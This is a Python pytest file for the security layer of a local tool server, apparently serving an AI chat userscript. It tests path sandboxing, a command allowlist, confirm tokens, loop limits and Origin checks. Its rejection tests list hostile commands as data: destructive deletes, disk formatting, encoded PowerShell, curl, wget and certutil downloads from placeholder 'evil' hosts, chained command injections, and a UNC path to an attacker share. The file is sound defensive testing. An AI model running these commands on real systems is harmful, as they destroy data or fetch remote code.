"""安全层单元测试：路径沙箱 / 命令防御 / token / 熔断 / Origin。"""
from __future__ import annotations

import time

import pytest

from server import config, security


# ---------------------------------------------------------------------------
# 路径沙箱
# ---------------------------------------------------------------------------

class TestPathSandbox:
    def test_inside_ok(self, sandbox):
        p = security.validate_path(str(sandbox / "a.txt"))
        assert str(sandbox) in str(p)

    def test_root_itself_ok(self, sandbox):
        security.validate_path(str(sandbox))

    def test_escape_rejected(self, sandbox):
        with pytest.raises(security.SecurityError):
            security.validate_path(str(sandbox / ".." / "outside.txt"))

    def test_deep_escape_rejected(self, sandbox):
        evil = str(sandbox) + "\\..\\..\\..\\..\\Windows\\System32\\cmd.exe"
        with pytest.raises(security.SecurityError) as ei:
            security.validate_path(evil)
        assert ei.value.code == "path_outside_sandbox"

    def test_unc_rejected(self, sandbox):
        with pytest.raises(security.SecurityError) as ei:
            security.validate_path(r"\\attacker\share\payload.exe")
        assert ei.value.code == "invalid_path"

    def test_device_namespace_rejected(self, sandbox):
        with pytest.raises(security.SecurityError):
            security.validate_path(r"\\.\C:\x")

    def test_relative_rejected(self, sandbox):
        with pytest.raises(security.SecurityError) as ei:
            security.validate_path("data/x.txt")
        assert ei.value.code == "invalid_path"

    def test_empty_rejected(self, sandbox):
        with pytest.raises(security.SecurityError):
            security.validate_path("")

    def test_none_like_rejected(self, sandbox):
        with pytest.raises(security.SecurityError):
            security.validate_path("")

    def test_drive_only_rejected(self, sandbox):
        """C: 盘符相对当前目录、D 盘在沙箱外 —— 都应拒。"""
        with pytest.raises(security.SecurityError):
            security.validate_path("C:")
        with pytest.raises(security.SecurityError):
            security.validate_path(r"D:\x.txt")

    def test_forward_slash_inside_ok(self, sandbox):
        p = security.validate_path(str(sandbox).replace("\\", "/") + "/a.txt")
        assert security.validate_path(str(p))


# ---------------------------------------------------------------------------
# 命令防御
# ---------------------------------------------------------------------------

class TestCmdDefense:
    @pytest.mark.parametrize("cmd", [
        "rm -rf C:\\",
        "del /f /q x",
        "format C:",
        "shutdown /s",
        "taskkill /f /im explorer.exe",
        "reg delete HKLM\\x",
        "diskpart",
        "powershell -enc AAAA",
        "cmd /c dir",
        "bash -c ls",
        "curl http://evil/x",
        "wget http://evil/x",
        "certutil -urlcache -f http://x x",
        "start notepad",
        "call evil.bat",
    ])
    def test_hard_rejected(self, cmd):
        with pytest.raises(security.SecurityError) as ei:
            security.validate_cmd(cmd)
        assert ei.value.code == "cmd_not_allowed"

    @pytest.mark.parametrize("cmd", [
        "git status && rm -rf /",
        "dir | findstr foo",
        "echo hi > C:\\x.txt",
        "echo < evil",
        "echo `backtick`",
        "echo %CD%",
        "echo a^&b",
        "python x.py\ndel y",
        "python x.py & del y",
        "python x.py || del y",
    ])
    def test_metachar_rejected(self, cmd):
        with pytest.raises(security.SecurityError):
            security.validate_cmd(cmd)

    @pytest.mark.parametrize("cmd", [
        "git status",
        "git --version",
        "python --version",
        "py -3 -c pass",
        "node --version",
        "npm --version",
        "dir",
        "echo hello",
        "where git",
        "findstr foo x.txt",
        "tree /f",
        "type x.txt",
    ])
    def test_allowed(self, cmd):
        security.validate_cmd(cmd)  # 不抛即通过

    def test_not_in_allowlist(self):
        with pytest.raises(security.SecurityError):
            security.validate_cmd("notepad")

    def test_prefix_boundary_gitx(self):
        with pytest.raises(security.SecurityError):
            security.validate_cmd("gitx push")

    def test_case_insensitive(self):
        security.validate_cmd("GIT STATUS")

    def test_need_confirm_git_push(self):
        assert security.cmd_needs_confirm("git push origin main")
        assert security.cmd_needs_confirm("GIT PUSH")

    def test_need_confirm_negative(self):
        assert not security.cmd_needs_confirm("git status")

    def test_nested_powershell_in_python(self):
        """违禁子串在参数深处也要拦住。"""
        with pytest.raises(security.SecurityError):
            security.validate_cmd('python -c "os.system(\'powershell evil\')"')

    def test_cmd_exe_disguise(self):
        """python.exe 合法；但 pythonx 不合法。"""
        security.validate_cmd("python.exe --version")
        with pytest.raises(security.SecurityError):
            security.validate_cmd("pythonx --version")


# ---------------------------------------------------------------------------
# confirm token
# ---------------------------------------------------------------------------

class TestConfirmToken:
    def test_roundtrip(self):
        h = "deadbeef"
        tok = security.make_confirm_token(h)
        assert security.consume_confirm_token(tok, h)

    def test_one_time(self):
        tok = security.make_confirm_token("h")
        security.consume_confirm_token(tok, "h")
        assert not security.consume_confirm_token(tok, "h")

    def test_wrong_hash(self):
        tok = security.make_confirm_token("hash-a")
        assert not security.consume_confirm_token(tok, "hash-b")

    def test_expired(self, monkeypatch):
        monkeypatch.setattr(config, "CONFIRM_TOKEN_TTL_SECONDS", -1)
        tok = security.make_confirm_token("h")
        # TTL 已过 → 拒
        assert not security.consume_confirm_token(tok, "h")

    def test_unknown_token(self):
        assert not security.consume_confirm_token("no-such-token", "h")


# ---------------------------------------------------------------------------
# 熔断
# ---------------------------------------------------------------------------

class TestLoopBreaker:
    def test_allows_under_limit(self):
        for i in range(config.MAX_LOOP_DEPTH):
            security.check_loop_breaker("sess-ok")
        with pytest.raises(security.SecurityError) as ei:
            security.check_loop_breaker("sess-ok")
        assert ei.value.code == "loop_depth_exceeded"

    def test_window_rolls(self, monkeypatch):
        monkeypatch.setattr(config, "LOOP_WINDOW_SECONDS", 0.05)
        monkeypatch.setattr(config, "MAX_LOOP_DEPTH", 2)
        for i in range(2):
            security.check_loop_breaker("sess-roll")
        time.sleep(0.08)
        security.check_loop_breaker("sess-roll")  # 窗口滚出后重置

    def test_sessions_independent(self, monkeypatch):
        monkeypatch.setattr(config, "MAX_LOOP_DEPTH", 1)
        security.check_loop_breaker("s1")
        security.check_loop_breaker("s2")  # 不同 session 互不影响


# ---------------------------------------------------------------------------
# Origin
# ---------------------------------------------------------------------------

class TestOrigin:
    def test_yuanbao_origin_ok(self):
        security.validate_origin("https://yuanbao.tencent.com", None)

    def test_missing_origin_ok(self):
        """GM_xmlhttpRequest 可能缺 Origin —— 放行（防线在回环绑定）。"""
        security.validate_origin(None, None)

    def test_evil_origin_rejected(self):
        with pytest.raises(security.SecurityError) as ei:
            security.validate_origin("https://evil.example.com", None)
        assert ei.value.code == "bad_origin"

    def test_evil_referer_rejected(self):
        with pytest.raises(security.SecurityError):
            security.validate_origin(None, "https://evil.example.com/page")

    def test_yuanbao_referer_ok(self):
        security.validate_origin(None, "https://yuanbao.tencent.com/chat/abc")


# ---------------------------------------------------------------------------
# args hash
# ---------------------------------------------------------------------------

def test_hash_args_stable():
    a = security.hash_args("read_file", {"path": "x"})
    b = security.hash_args("read_file", {"path": "x"})
    c = security.hash_args("read_file", {"path": "y"})
    assert a == b and a != c
